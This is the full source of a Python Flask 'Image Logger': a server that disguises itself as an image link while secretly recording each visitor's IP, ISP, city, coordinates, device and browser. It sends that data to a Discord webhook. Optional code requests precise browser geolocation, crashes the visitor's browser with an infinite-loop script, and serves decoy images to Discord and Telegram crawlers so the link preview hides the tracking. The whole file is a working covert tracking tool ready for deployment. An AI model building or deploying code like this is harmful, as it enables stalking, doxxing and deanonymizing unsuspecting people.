from flask import Flask, request, Response
import requests, base64, httpagentparser, traceback

app = Flask(__name__)

config = {
    "webhook": "",
    "image": "https://i.imgur.com/your-image.jpg",
    "imageArgument": True,
    "username": "Image Logger",
    "color": 0x00FFFF,
    "crashBrowser": False,
    "accurateLocation": False,
    "message": {
        "doMessage": False,
        "message": "",
        "richMessage": True,
    },
    "vpnCheck": 1,
    "linkAlerts": True,
    "buggedImage": True,
    "antiBot": 1,
    "redirect": {
        "redirect": False,
        "page": "https://example.com"
    },
}

blacklistedIPs = ("27", "104", "143", "164")

def botCheck(ip, useragent):
    if ip.startswith(("34", "35")):
        return "Discord"
    elif useragent.startswith("TelegramBot"):
        return "Telegram"
    return False

def makeReport(ip, useragent=None, coords=None, endpoint="N/A", url=False):
    if ip.startswith(blacklistedIPs):
        return

    bot = botCheck(ip, useragent)
    if bot:
        if config["linkAlerts"]:
            requests.post(config["webhook"], json={
                "username": config["username"],
                "content": "",
                "embeds": [{
                    "title": "Image Logger - Link Sent",
                    "color": config["color"],
                    "description": f"Link sent in chat!\n\n**Endpoint:** `{endpoint}`\n**IP:** `{ip}`\n**Platform:** `{bot}`",
                }],
            })
        return

    ping = "@everyone"
    info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()

    if info["proxy"]:
        if config["vpnCheck"] == 2:
            return
        if config["vpnCheck"] == 1:
            ping = ""

    if info["hosting"]:
        if config["antiBot"] == 4 and not info["proxy"]:
            return
        if config["antiBot"] == 3:
            return
        if config["antiBot"] == 2 and not info["proxy"]:
            ping = ""
        if config["antiBot"] == 1:
            ping = ""

    os_name, browser = httpagentparser.simple_detect(useragent)

    embed = {
        "username": config["username"],
        "content": ping,
        "embeds": [{
            "title": "Image Logger - IP Logged",
            "color": config["color"],
            "description": f"""**User opened the original image!**

**Endpoint:** `{endpoint}`

**IP Info:**
> **IP:** `{ip or 'Unknown'}`
> **ISP:** `{info['isp'] or 'Unknown'}`
> **ASN:** `{info['as'] or 'Unknown'}`
> **Country:** `{info['country'] or 'Unknown'}`
> **Region:** `{info['regionName'] or 'Unknown'}`
> **City:** `{info['city'] or 'Unknown'}`
> **Coords:** `{str(info['lat']) + ', ' + str(info['lon']) if not coords else coords.replace(',', ', ')}` ({'Approximate' if not coords else 'Precise'})
> **Timezone:** `{info['timezone'].split('/')[1].replace('_', ' ') if info['timezone'] else 'Unknown'}`
> **Mobile:** `{info['mobile']}`
> **VPN:** `{info['proxy']}`
> **Bot:** `{info['hosting'] if info['hosting'] and not info['proxy'] else 'Possibly' if info['hosting'] else 'False'}`

**System Info:**
> **OS:** `{os_name}`
> **Browser:** `{browser}`

**User Agent:**
```
{useragent}
```""",
        }],
    }

    if url:
        embed["embeds"][0]["thumbnail"] = {"url": url}

    requests.post(config["webhook"], json=embed)
    return info

loading_image = base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def handle(path):
    try:
        ip = request.headers.get('x-forwarded-for', request.remote_addr)
        ua = request.headers.get('user-agent', '')

        if config["imageArgument"]:
            url_param = request.args.get("url") or request.args.get("id")
            if url_param:
                image_url = base64.b64decode(url_param.encode()).decode()
            else:
                image_url = config["image"]
        else:
            image_url = config["image"]

        bot = botCheck(ip, ua)

        if bot:
            if config["buggedImage"]:
                r = Response(loading_image, mimetype='image/jpeg')
                r.headers['Content-Type'] = 'image/jpeg'
            else:
                r = Response(status=302)
                r.headers['Location'] = image_url
            makeReport(ip, endpoint=request.path, url=image_url)
            return r

        data = f'''<style>body{{margin:0;padding:0;}}
div.img{{background-image:url('{image_url}');background-position:center center;background-repeat:no-repeat;background-size:contain;width:100vw;height:100vh;}}
</style><div class="img"></div>'''

        g = request.args.get("g")
        if g and config["accurateLocation"]:
            location = base64.b64decode(g.encode()).decode()
            result = makeReport(ip, ua, location, request.path, url=image_url)
        else:
            result = makeReport(ip, ua, endpoint=request.path, url=image_url)

        message = config["message"]["message"]
        if config["message"]["richMessage"] and result:
            message = message.replace("{ip}", ip or "")
            message = message.replace("{isp}", result.get("isp", ""))
            message = message.replace("{asn}", str(result.get("as", "")))
            message = message.replace("{country}", result.get("country", ""))
            message = message.replace("{region}", result.get("regionName", ""))
            message = message.replace("{city}", result.get("city", ""))
            message = message.replace("{lat}", str(result.get("lat", "")))
            message = message.replace("{long}", str(result.get("lon", "")))
            message = message.replace("{timezone}", result.get("timezone", ""))
            message = message.replace("{mobile}", str(result.get("mobile", "")))
            message = message.replace("{vpn}", str(result.get("proxy", "")))
            message = message.replace("{bot}", str(result.get("hosting", "")))
            message = message.replace("{browser}", httpagentparser.simple_detect(ua)[1])
            message = message.replace("{os}", httpagentparser.simple_detect(ua)[0])

        if config["message"]["doMessage"]:
            data = message

        if config["crashBrowser"]:
            data = message + '<script>setTimeout(function(){for(var i=69420;i==i;i*=i){console.log(i)}},100)</script>'

        if config["redirect"]["redirect"]:
            data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'

        if config["accurateLocation"]:
            data += """<script>
var u=window.location.href;
if(!u.includes("g=")){navigator.geolocation&&navigator.geolocation.getCurrentPosition(function(c){
u+=((u.includes("?"))?"&g=":"?g=")+btoa(c.coords.latitude+","+c.coords.longitude).replace(/=/g,"%3D");
location.replace(u);});}
</script>"""

        return Response(data, mimetype='text/html')

    except Exception as e:
        makeReport(ip, ua, endpoint=request.path)
        return Response("500 Internal Server Error", status=500)
